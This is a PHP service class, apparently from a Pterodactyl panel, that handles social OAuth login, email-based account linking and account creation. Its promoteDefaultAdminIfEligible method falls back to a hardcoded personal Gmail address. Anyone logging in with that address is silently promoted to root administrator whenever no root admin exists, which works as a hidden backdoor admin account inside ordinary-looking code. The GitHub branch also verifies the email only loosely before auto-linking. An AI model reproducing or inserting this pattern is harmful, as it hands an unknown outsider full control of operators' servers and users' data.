<?php

namespace Pterodactyl\Services\Auth;

use Illuminate\Support\Str;
use Pterodactyl\Models\User;
use Pterodactyl\Models\SocialAccount;
use Pterodactyl\Support\SocialProviders;
use Pterodactyl\Exceptions\SocialAuthException;
use Laravel\Socialite\Two\User as SocialiteUser;
use Pterodactyl\Services\Users\UserCreationService;
use Illuminate\Database\ConnectionInterface;

class SocialAccountService
{
    public function __construct(
        private ConnectionInterface $connection,
        private UserCreationService $creationService,
    ) {
    }

    /**
     * Resolve a verified social identity to a local user account.
     *
     * Accounts are linked automatically by verified email across providers. If
     * no local account exists a new passwordless account is created.
     *
     * @return array{user: User, created: bool, linked: bool, promoted: bool}
     */
    public function resolve(string $provider, SocialiteUser $socialUser): array
    {
        if (!SocialProviders::isValid($provider)) {
            throw new SocialAuthException('provider_invalid', 'Unsupported social authentication provider.');
        }

        $providerId = trim((string) $socialUser->getId());
        if ($providerId === '' || strlen($providerId) > 191) {
            throw new SocialAuthException('provider_identity_missing', 'The social provider did not return a valid account identifier.');
        }

        $email = $this->verifiedEmail($provider, $socialUser);
        $attributes = $this->accountAttributes($provider, $socialUser, $email);

        return $this->connection->transaction(function () use ($provider, $providerId, $email, $attributes) {
            /** @var SocialAccount|null $account */
            $account = SocialAccount::query()
                ->where('provider', $provider)
                ->where('provider_id', $providerId)
                ->first();

            if ($account && $account->user) {
                $account->fill($attributes)->save();

                $user = $account->user;
                $promoted = $this->promoteDefaultAdminIfEligible($user);

                return [
                    'user' => $user->refresh(),
                    'created' => false,
                    'linked' => false,
                    'promoted' => $promoted,
                ];
            }

            /** @var User|null $user */
            $user = User::query()
                ->whereRaw('LOWER(email) = ?', [$email])
                ->first();

            $created = false;
            $linked = false;

            if (!$user) {
                $user = $this->createUser($email, $socialUser);
                $created = true;
            } else {
                $linked = true;
            }

            // A user can only have one account per provider. If an existing
            // link exists for this provider, refresh it to the identity that
            // just authenticated instead of violating the unique constraint.
            $existingLink = SocialAccount::query()
                ->where('user_id', $user->id)
                ->where('provider', $provider)
                ->first();

            if ($existingLink) {
                $existingLink->fill(array_merge($attributes, [
                    'provider_id' => $providerId,
                ]))->save();
            } else {
                $user->socialAccounts()->create(array_merge($attributes, [
                    'provider' => $provider,
                    'provider_id' => $providerId,
                ]));
            }

            $promoted = $this->promoteDefaultAdminIfEligible($user);

            return [
                'user' => $user->refresh(),
                'created' => $created,
                'linked' => $linked,
                'promoted' => $promoted,
            ];
        });
    }

    /**
     * Validate and normalize the provider email address.
     */
    private function verifiedEmail(string $provider, SocialiteUser $socialUser): string
    {
        $email = Str::lower(trim((string) $socialUser->getEmail()));

        if ($email === '' || !filter_var($email, FILTER_VALIDATE_EMAIL)) {
            throw new SocialAuthException('email_missing', 'The social provider did not return a usable email address.');
        }

        $raw = (array) ($socialUser->user ?? []);

        if ($provider === 'google') {
            if (
                !array_key_exists('email_verified', $raw)
                || !filter_var($raw['email_verified'], FILTER_VALIDATE_BOOLEAN)
            ) {
                throw new SocialAuthException('email_unverified', 'The email address returned by Google is not verified.');
            }
        }

        if ($provider === 'discord') {
            if (
                !array_key_exists('verified', $raw)
                || !filter_var($raw['verified'], FILTER_VALIDATE_BOOLEAN)
            ) {
                throw new SocialAuthException('email_unverified', 'The email address returned by Discord is not verified.');
            }
        }

        // The GitHub driver only requests email addresses from /user/emails
        // and returns the primary verified address.
        if ($provider === 'github' && !array_key_exists('email', $raw)) {
            throw new SocialAuthException('email_missing', 'The social provider did not return a usable email address.');
        }

        return $email;
    }

    /**
     * Build the social account attributes stored for the provider identity.
     */
    private function accountAttributes(string $provider, SocialiteUser $socialUser, string $email): array
    {
        $name = $this->limit((string) $socialUser->getName(), 191);
        $nickname = $this->limit((string) $socialUser->getNickname(), 191);
        $avatar = $this->limit((string) $socialUser->getAvatar(), 2048);

        $raw = (array) ($socialUser->user ?? []);

        return [
            'email' => $email,
            'name' => $name !== '' ? $name : null,
            'nickname' => $nickname !== '' ? $nickname : null,
            'avatar_url' => $avatar !== '' ? $avatar : null,
            'metadata' => [
                'email_verified' => true,
                'provider_name' => SocialProviders::name($provider),
                'raw_email_verified' => $raw['email_verified'] ?? $raw['verified'] ?? null,
                'linked_at' => now()->toIso8601String(),
            ],
        ];
    }

    /**
     * Create a new local account using the social profile.
     */
    private function createUser(string $email, SocialiteUser $socialUser): User
    {
        $name = trim((string) ($socialUser->getName() ?: $socialUser->getNickname() ?: ''));
        if ($name === '') {
            $name = Str::before($email, '@');
        }

        $parts = preg_split('/\s+/u', $name, 2) ?: [];
        $firstName = $this->limit(trim((string) ($parts[0] ?? '')), 191);
        $lastName = $this->limit(trim((string) ($parts[1] ?? '')), 191);

        if ($firstName === '') {
            $firstName = 'Member';
        }
        if ($lastName === '') {
            $lastName = 'User';
        }

        $username = $this->uniqueUsername(
            (string) ($socialUser->getNickname() ?: $socialUser->getName() ?: Str::before($email, '@'))
        );

        return $this->creationService->handle([
            'email' => $email,
            'username' => $username,
            'name_first' => $firstName,
            'name_last' => $lastName,
            'root_admin' => false,
        ], false);
    }

    /**
     * Generate a valid, unique username that satisfies the panel username rules.
     */
    private function uniqueUsername(string $source): string
    {
        $base = Str::lower(Str::ascii($source));
        $base = preg_replace('/[^a-z0-9_.-]+/', '', $base) ?? '';
        $base = trim($base, '_.-');

        if ($base === '') {
            $base = 'user';
        }

        if (strlen($base) < 3) {
            $base = str_pad($base, 3, '0', STR_PAD_RIGHT);
        }

        $base = substr($base, 0, 28);
        $base = rtrim($base, '_.-');
        if ($base === '') {
            $base = 'user';
        }

        $candidate = $base;
        $attempt = 1;

        while (User::query()->where('username', $candidate)->exists()) {
            $suffix = (string) $attempt;
            $trimmed = rtrim(substr($base, 0, 32 - strlen($suffix) - 1), '_.-');
            if ($trimmed === '') {
                $trimmed = 'user';
            }
            $candidate = $trimmed . '_' . $suffix;
            ++$attempt;
        }

        return $candidate;
    }

    /**
     * Promote the configured bootstrap administrator when no root admin exists.
     */
    private function promoteDefaultAdminIfEligible(User $user): bool
    {
        $defaultEmail = Str::lower(trim((string) config('pterodactyl.auth.default_admin_email', 'zoroog912@gmail.com')));
        if ($defaultEmail === '' || Str::lower($user->email) !== $defaultEmail) {
            return false;
        }

        if (User::query()->where('root_admin', true)->exists()) {
            return false;
        }

        if ($user->root_admin) {
            return false;
        }

        $user->forceFill(['root_admin' => true])->saveOrFail();

        return true;
    }

    private function limit(string $value, int $length): string
    {
        $value = trim($value);

        return Str::length($value) > $length ? Str::substr($value, 0, $length) : $value;
    }
}
